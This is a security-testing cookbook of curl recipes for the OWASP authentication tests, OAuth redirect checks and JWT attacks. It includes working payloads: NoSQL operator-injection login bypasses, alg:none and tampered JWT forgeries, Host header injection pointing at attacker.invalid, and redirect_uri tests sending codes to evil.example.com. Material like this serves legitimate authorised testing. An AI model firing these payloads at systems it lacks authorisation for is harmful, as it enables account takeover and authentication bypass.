# Authentication Testing Cookbook

Concrete recipes for every WSTG-ATHN test plus OAuth 2.0 and JWT testing.
Substitute real in-scope values for `<url>`, `<host>`, `<TOKEN>`, `<email>`,
and `<password>`.

---

## 1. Credential Transport (WSTG-ATHN-01)

### HTTP availability check
```bash
curl -sS -o /dev/null -w '%{http_code} %{redirect_url}\n' --max-time 10 \
  'http://<host>/login'
```

### Analysis
- `200` on HTTP → login page served over plaintext → finding.
- `301`/`302` to `https://` → correct redirect.
- Check for `Strict-Transport-Security` on the HTTPS response:
```bash
curl -sSI --max-time 10 'https://<host>/login' | grep -i 'strict-transport'
```
- Missing HSTS header on a login page → finding (Medium).

---

## 2. Default Credentials (WSTG-ATHN-02)

### Single-attempt test
```bash
curl -sS -X POST --max-time 15 '<url>/login' \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@<host>","password":"admin"}'
```

### Analysis
- `200` with session cookie/JWT → default credentials accepted → Critical.
- `401`/`403` or error message → clean.
- One attempt only. If the product has documented defaults, test that pair.

---

## 3. Account Enumeration (WSTG-ATHN-03)

### Response differential analysis
```bash
# Valid email, wrong password
curl -sS -w '\n%{http_code} %{size_download} %{time_total}' --max-time 15 \
  -X POST '<url>/login' -H 'Content-Type: application/json' \
  -d '{"email":"known_user@example.com","password":"wrong"}'

# Invalid email, wrong password
curl -sS -w '\n%{http_code} %{size_download} %{time_total}' --max-time 15 \
  -X POST '<url>/login' -H 'Content-Type: application/json' \
  -d '{"email":"nonexistent_fakeuser@example.com","password":"wrong"}'
```

### Registration endpoint enumeration
```bash
curl -sS -X POST --max-time 15 '<url>/api/Users' \
  -H 'Content-Type: application/json' \
  -d '{"email":"known_user@example.com","password":"Test12345!"}'
```

### Analysis
- Different error messages ("user not found" vs "invalid password") → finding.
- Different response lengths or status codes → finding.
- Timing difference >200ms (consistent across 3 attempts) → finding.
- Registration "email already in use" → enumeration via registration.
- Identical responses for both → clean.

---

## 4. Rate Limiting / Lockout (WSTG-ATHN-04)

### 3-attempt observation
```bash
for i in 1 2 3; do
  curl -sS -o /dev/null -w "%{http_code}\n" --max-time 15 \
    -X POST '<url>/login' -H 'Content-Type: application/json' \
    -d '{"email":"admin@<host>","password":"wrong'$i'"}'
done
```

### Analysis
- `429` or `Retry-After` header → rate limiting present (clean).
- CAPTCHA challenge in response body → rate limiting present.
- All `401` with no delay → no rate limiting → finding (Medium).
- Account lockout notification in response → lockout mechanism present.

---

## 5. Auth Bypass via Direct Resource Access (WSTG-ATHN-02, extended)

### Request protected resources without credentials
```bash
# No auth header
curl -sS -w '\n%{http_code}' --max-time 10 '<url>/admin'
curl -sS -w '\n%{http_code}' --max-time 10 '<url>/api/v1/users'
curl -sS -w '\n%{http_code}' --max-time 10 '<url>/dashboard'
curl -sS -w '\n%{http_code}' --max-time 10 '<url>/api/v1/me'
```

### Analysis
- `200` with actual admin/user data → auth bypass → Critical.
- `200` with login form (soft-404) → false positive. **Check the body.**
- `302` to `/login` or `401` → clean.
- `403` → access denied but page exists (note for authorization testing).

---

## 6. Remember-Me Token Analysis (WSTG-ATHN-05)

### Capture remember-me cookie
```bash
curl -sS -X POST --max-time 15 '<url>/login' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<email>","password":"<password>","remember":true}' \
  -c - | grep -i 'remember\|token\|persistent'
```

### Analysis
- Base64-decode the cookie value: does it contain plaintext credentials?
- Is it just the email or user ID with no MAC? → predictable → finding.
- Check cookie flags: missing `HttpOnly`, `Secure`, `SameSite` → finding.

---

## 7. Password Policy (WSTG-ATHN-07)

### Test weak password acceptance
```bash
curl -sS -X POST --max-time 15 '<url>/api/Users' \
  -H 'Content-Type: application/json' \
  -d '{"email":"testuser_policy@example.com","password":"a"}'
```

### Analysis
- `200`/`201` with account created → weak passwords accepted → finding.
- `400` with "password must be at least X characters" → policy enforced.
- Only client-side validation (JS alert but no server rejection) → finding.

---

## 8. Password Reset (WSTG-ATHN-08)

### Request a reset
```bash
curl -sS -X POST --max-time 15 '<url>/rest/user/forgot-password' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<email>"}'
```

### Host header injection
```bash
curl -sS -X POST --max-time 15 '<url>/rest/user/forgot-password' \
  -H 'Content-Type: application/json' \
  -H 'Host: attacker.invalid' \
  -d '{"email":"<email>"}'
```

### Token analysis (if accessible)
- Decode the reset token: is it Base64 of email? Sequential? Timestamp?
- Test reuse: use the same token twice.
- Test expiry: use a token after a long delay.

### Analysis
- Reset email uses the injected Host value → Critical.
- Predictable token → High.
- Token reuse after successful reset → Medium.

---

## 9. Password Change (WSTG-ATHN-09)

### Change without current password
```bash
curl -sS -X POST --max-time 15 '<url>/api/user/change-password' \
  -H 'Content-Type: application/json' \
  -H 'Authorization: Bearer <TOKEN>' \
  -d '{"new":"NewPassword123!","repeat":"NewPassword123!"}'
```

### Change another user's password (horizontal)
```bash
curl -sS -X POST --max-time 15 '<url>/api/user/change-password' \
  -H 'Content-Type: application/json' \
  -H 'Authorization: Bearer <YOUR_TOKEN>' \
  -d '{"userId":"OTHER_USER_ID","current":"x","new":"NewPassword123!","repeat":"NewPassword123!"}'
```

### Analysis
- Successful change without current password → High.
- Successful change of another user's password → Critical.
- Sessions not invalidated after password change → Medium.

---

## 10. NoSQL Auth Bypass (MongoDB)

### Operator injection
```bash
curl -sS -X POST --max-time 15 '<url>/login' \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":{"$ne":""}}'
```

### Multi-target operator injection
```bash
curl -sS -X POST --max-time 15 '<url>/login' \
  -H 'Content-Type: application/json' \
  -d '{"username":{"$in":["admin","administrator"]},"password":{"$ne":""}}'
```

### Analysis
- Session cookie or JWT set → auth bypass confirmed → Critical.
- No auth artifact → operator is sanitised or not processed → clean.

---

## 11. OAuth 2.0 / OIDC Testing

### Redirect URI validation
```bash
# Open redirect via redirect_uri
curl -sS -o /dev/null -w '%{http_code} %{redirect_url}\n' --max-time 10 \
  '<auth_server>/authorize?client_id=<id>&redirect_uri=https://evil.example.com&response_type=code&scope=openid'

# Subdomain bypass attempt
curl -sS -o /dev/null -w '%{http_code} %{redirect_url}\n' --max-time 10 \
  '<auth_server>/authorize?client_id=<id>&redirect_uri=https://evil.legitimate.com&response_type=code'

# Path traversal bypass
curl -sS -o /dev/null -w '%{http_code} %{redirect_url}\n' --max-time 10 \
  '<auth_server>/authorize?client_id=<id>&redirect_uri=https://legitimate.com/callback/../../../evil&response_type=code'
```

### State parameter validation
```bash
# Request without state parameter
curl -sS -o /dev/null -w '%{http_code}\n' --max-time 10 \
  '<auth_server>/authorize?client_id=<id>&redirect_uri=<valid_uri>&response_type=code'
```

### Scope escalation
```bash
curl -sS -o /dev/null -w '%{http_code}\n' --max-time 10 \
  '<auth_server>/authorize?client_id=<id>&redirect_uri=<valid_uri>&response_type=code&scope=admin+openid+profile'
```

### Analysis
- Redirect to attacker domain → Critical.
- Authorization succeeds without `state` → CSRF on OAuth flow → High.
- Elevated scope granted without additional consent → scope escalation → High.

---

## 12. JWT Analysis

### Decode and inspect
```bash
# Decode header
echo '<JWT_HEADER>' | tr '_-' '/+' | base64 -d 2>/dev/null | python3 -m json.tool

# Decode payload
echo '<JWT_PAYLOAD>' | tr '_-' '/+' | base64 -d 2>/dev/null | python3 -m json.tool
```

### alg:none test
```bash
# Create a JWT with alg: "none" and no signature
HEADER=$(echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '/+' '_-')
PAYLOAD=$(echo -n '{"sub":"admin","admin":true,"exp":9999999999}' | base64 | tr -d '=' | tr '/+' '_-')

curl -sS --max-time 15 '<url>/api/protected' \
  -H "Authorization: Bearer ${HEADER}.${PAYLOAD}."
```

### Claim tampering
```bash
# Modify the sub or role claim in the payload, keep the original signature
# If the server accepts it, signature verification is broken
PAYLOAD=$(echo -n '{"sub":"admin","role":"superadmin","exp":9999999999}' | base64 | tr -d '=' | tr '/+' '_-')

curl -sS --max-time 15 '<url>/api/protected' \
  -H "Authorization: Bearer <original_header>.${PAYLOAD}.<original_signature>"
```

### Analysis
- `alg:none` accepted → Critical (no signature verification).
- Claim tampering accepted → Critical (signature not validated).
- Expired token accepted (`exp` in the past) → High.
- Missing audience (`aud`) validation → Medium.
- Weak or guessable secret (obvious from token structure) → High.

---

## 13. MFA Bypass Testing

### Step-skipping
```bash
# After entering username/password, skip the MFA step and go directly to
# the post-auth resource
curl -sS --max-time 15 '<url>/dashboard' \
  -H 'Cookie: session=<pre_mfa_session_cookie>'
```

### Response manipulation
Intercept the MFA verification response — if the server uses a client-side
flag (`{"mfa_required": true}`), test if changing it to `false` bypasses MFA.

### Analysis
- Access to post-auth content with pre-MFA session → MFA bypass → Critical.
- Server enforces MFA server-side regardless of client response → clean.
